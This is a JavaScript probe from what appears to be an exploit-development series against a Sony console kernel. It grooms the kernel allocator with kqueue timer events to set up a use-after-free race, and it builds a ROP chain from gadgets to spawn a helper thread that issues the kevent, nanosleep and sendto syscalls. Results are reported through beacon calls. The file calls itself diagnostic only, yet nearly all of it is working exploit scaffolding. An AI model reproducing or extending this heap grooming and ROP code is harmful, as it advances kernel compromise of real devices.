// probe525 — EVFILT -15 allocator-drain oracle.
//
// Why this differs from probe523: the allocator audit says a free lands in the
// 23/17 Sony free bucket (cache[0]); malloc pops the 125-entry alloc bucket
// (cache[1]). The only path from cache[0] to cache[1] is a 7-item dump when
// cache[0] hits 23. probe523 freed 48 victim hooks into whatever cache[1]
// already held, so the 48 primer adds very likely popped the pre-existing
// stock instead of the victim chunks (runs 1526/1527: count=0).
//
// This probe separates the two jobs probe523 asked the decoys to do:
//   * KD=450 past-due decoys on kqD build the worker backlog (timing);
//   * D=250 NON-FIRING far-future timer hooks on kqZ drain cache[1], after the
//     decoys have fired and freed (allocator).
// Then it arms the victims and triggers the single delete+add changelist.
// With cache[1] empty, the victim frees dump 7-at-a-time into cache[1] and the
// primer adds should pop those chunks first.
//
// Diagnostic only: no write target, no slide, no bind carrier. EV_DISABLE on
// the victims is mandatory (a missed task becomes inert, not a panic).
const SYS = { kqueue: 362, kevent: 363, socketpair: 135, sendto: 133, recvfrom: 29, nanosleep: 240, poll: 209 };
const KD = 450, D = 250, KV = 48, N = 48, BIG = 0x401;
const DEC_FLAGS = 0x0011fff1;   // EV_ADD|EV_ONESHOT, filter -15
const DRAIN_FLAGS = 0x0011fff1; // EV_ADD|EV_ONESHOT, filter -15
const VIC_FLAGS = 0x0019fff1;   // EV_ADD|EV_ONESHOT|EV_DISABLE, filter -15
const DEL_FLAGS = 0x0002fff1;   // EV_DELETE, filter -15
const PRI_FLAGS = 0x0011fff1;   // EV_ADD|EV_ONESHOT, filter -15
let decCh = 0, drainCh = 0, vicCh = 0, trigCh = 0, evbuf = 0, pbig = 0, diag = 0;
let tsPast = 0, tsFuture = 0, tsZero = 0, sleep200 = 0, sleep50 = 0, sleep1 = 0, parkTs = 0;
let sp = 0, hbuf = 0, spRd = -1, spWr = -1;
let kqD = -1, kqZ = -1, kqV = -1;
let basePoll = -2, baseEr = -1, helper = -2, hw = -2, countA = -2, countB = -2;
let diagVal = -2, id0 = -1, d0 = -1, p1 = -2, p1e = -1;
let param = 0;
const HOLD = false;
function fillEvents(base, count, ident0, flags, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, flags);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillTrigger() {
  // 48 deletes first, then 48 adds. Do not interleave.
  for (let i = 0; i < KV; i++) {
    const b = trigCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, DEL_FLAGS);
    write32(b + 0xc, 0);
    write64(b + 0x10, 0n);
    write64(b + 0x18, 0n);
  }
  for (let i = 0; i < KV; i++) {
    const b = trigCh + (KV + i) * 0x20;
    write64(b, BigInt(0x9000 + i));
    write32(b + 8, PRI_FLAGS);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsFuture);
    write64(b + 0x18, 0n);
  }
}
function buildBig() {
  for (let i = 0; i < BIG; i++) { write32(pbig + i * 8, 0xffffffff); write32(pbig + i * 8 + 4, 0); }
}
function makeThread(t, stSize, body) {
  const st = malloc(stSize);
  const p = malloc(0x68);
  const tl = malloc(0x40), ct = malloc(8), pt = malloc(8);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(p + 0x00, t.pop_rax);
  write64(p + 0x10, st);
  write64(p + 0x18, 0x400);
  write64(p + 0x20, tl);
  write64(p + 0x30, ct);
  write64(p + 0x38, pt);
  return p;
}
function poc_prepare() {
  decCh = malloc(KD * 0x20);
  drainCh = malloc(D * 0x20);
  vicCh = malloc(KV * 0x20);
  trigCh = malloc(2 * KV * 0x20);
  evbuf = malloc(N * 0x20);
  pbig = malloc(BIG * 8);
  diag = malloc(8);
  write64(diag, 0n);
  tsPast = malloc(16); tsFuture = malloc(16); tsZero = malloc(16);
  sleep200 = malloc(16); sleep50 = malloc(16); sleep1 = malloc(16); parkTs = malloc(16);
  sp = malloc(8); hbuf = malloc(8); write8(hbuf, 0x42);
  write64(tsPast, 0xffffffffffffffffn); write64(tsPast + 8, 0n);
  write64(tsFuture, 99n); write64(tsFuture + 8, 0n);
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  write64(sleep200, 0n); write64(sleep200 + 8, 200000n); // 200 us: let decoys fire/free
  write64(sleep50, 0n); write64(sleep50 + 8, 50000n);    // 50 us: let victims enqueue
  write64(sleep1, 1n); write64(sleep1 + 8, 0n);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  globalThis.POC_ROUNDS = 5;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (HOLD) return [ER];
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqZ' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqV' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sp], tag: 'sp' },
    ER];
  if (R === 1) {
    buildBig();
    fillEvents(decCh, KD, 0x1000, DEC_FLAGS, tsPast);
    fillEvents(drainCh, D, 0x2000, DRAIN_FLAGS, tsFuture); // non-firing drainers
    fillEvents(vicCh, KV, 0x7000, VIC_FLAGS, tsPast);
    fillTrigger();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (!param) {
      param = makeThread(t, 0x2000, (hb, hH) => {
        const ev = (kq, list, n) => {
          hb.push(t.pop_rax); hb.push(SYS.kevent);
          hb.push(t.pop_rdi); hb.push(kq);
          hb.push(t.pop_rsi); hb.push(list);
          hb.push(t.pop_rdx); hb.push(n);
          hb.push(t.pop_rcx); hb.push(0);
          hb.push(t.pop_r8); hb.push(0);
          hb.push(t.pop_r9); hb.push(0);
          hb.push(t.syscall_wrapper);
        };
        const nap = (ts) => {
          hb.push(t.pop_rax); hb.push(SYS.nanosleep);
          hb.push(t.pop_rdi); hb.push(ts);
          hb.push(t.pop_rsi); hb.push(0);
          hb.push(t.syscall_wrapper);
        };
        // 1. Build the worker backlog with past-due decoys.
        ev(kqD, decCh, KD);
        nap(sleep200);
        // 2. Drain cache[1] with far-future timer hooks (no tasks, no frees).
        ev(kqZ, drainCh, D);
        // 3. Arm the past-due victims, let their callouts enqueue.
        ev(kqV, vicCh, KV);
        nap(sleep50);
        // 4. Delete them and add far-future primers in one syscall.
        ev(kqV, trigCh, 2 * KV);
        hb.push(t.pop_rdi); hb.push(diag);
        hb.push(t.store_rax);
        hb.push(t.pop_rax); hb.push(SYS.sendto);
        hb.push(t.pop_rdi); hb.push(spWr);
        hb.push(t.pop_rsi); hb.push(hbuf);
        hb.push(t.pop_rdx); hb.push(1);
        hb.push(t.pop_rcx); hb.push(0);
        hb.push(t.pop_r8); hb.push(0);
        hb.push(t.pop_r9); hb.push(0);
        hb.push(t.syscall_wrapper);
        const loop = hb.length;
        nap(parkTs);
        hb.push(t.pop_rsp); hb.push(hH + loop * 8);
      });
    }
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, BIG, 0], tag: 'basePoll' },
      { address: thrNew, args: [param, 0x68], tag: 'helper' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep200, 0], tag: 'mainWait' },
      ER];
  }
  if (R === 2) return [
    { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [spRd, hbuf, 1, 0x80, 0, 0], tag: 'hw' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqV, 0, 0, evbuf, N, tsZero], tag: 'countA' },
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, BIG, 0], tag: 'p1' },
    ER];
  if (R === 3) return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep1, 0], tag: 'sleep1' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqV, 0, 0, evbuf, N, tsZero], tag: 'countB' },
    ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => {
    try {
      const x = BigInt.asUintN(64, p);
      if (x < 0x800000000n || x >= 0x900000000n) return -1;
      return read_uint32(read_memory(Number(x), 4, 'e'), 0);
    } catch (e) { return -1; }
  };
  const u32 = (addr) => {
    try { return read_uint32(read_memory(addr, 4, 'r'), 0); } catch (e) { return -1; }
  };
  if (HOLD) { beacon('P525HOLD', 'EVFILT drain oracle'); return true; }
  if (R === 0) {
    kqD = num(v[1]); kqZ = num(v[2]); kqV = num(v[3]);
    try { spRd = read_uint32(read_memory(sp, 4, 's'), 0); spWr = read_uint32(read_memory(sp + 4, 4, 's'), 0); } catch (e) {}
    beacon('P525R', `kqD=${kqD}|kqZ=${kqZ}|kqV=${kqV}|sp=${spRd},${spWr}`);
    return false;
  }
  if (R === 1) {
    basePoll = num(v[1]); helper = num(v[2]);
    const ep = v[4]; if (ep !== null && ep !== undefined) baseEr = errnoAt(ep);
    beacon('P525B', `base=${basePoll}/${baseEr}|helper=${helper}|D=${D}|KD=${KD}|KV=${KV}|stk=0x2000`);
    return false;
  }
  if (R === 2) {
    hw = num(v[1]); countA = num(v[2]); p1 = num(v[3]);
    const ep = v[4]; if (ep !== null && ep !== undefined) p1e = errnoAt(ep);
    diagVal = u32(diag); id0 = u32(evbuf); d0 = u32(evbuf + 0x10);
    beacon('P525A', `hw=${hw}|countA=${countA}|diag=${diagVal}|id0=0x${(id0 >>> 0).toString(16)}|d0=${d0}|maxf=${p1}/${p1e}`);
    return false;
  }
  if (R === 3) {
    countB = num(v[2]);
    id0 = u32(evbuf); d0 = u32(evbuf + 0x10);
    beacon('P525C', `countB=${countB}|id0=0x${(id0 >>> 0).toString(16)}|d0=${d0}`);
    return false;
  }
  beacon('P525', `base=${basePoll}/${baseEr}|countA=${countA}|countB=${countB}|diag=${diagVal}`);
  return false;
}
function poc_finish() {}
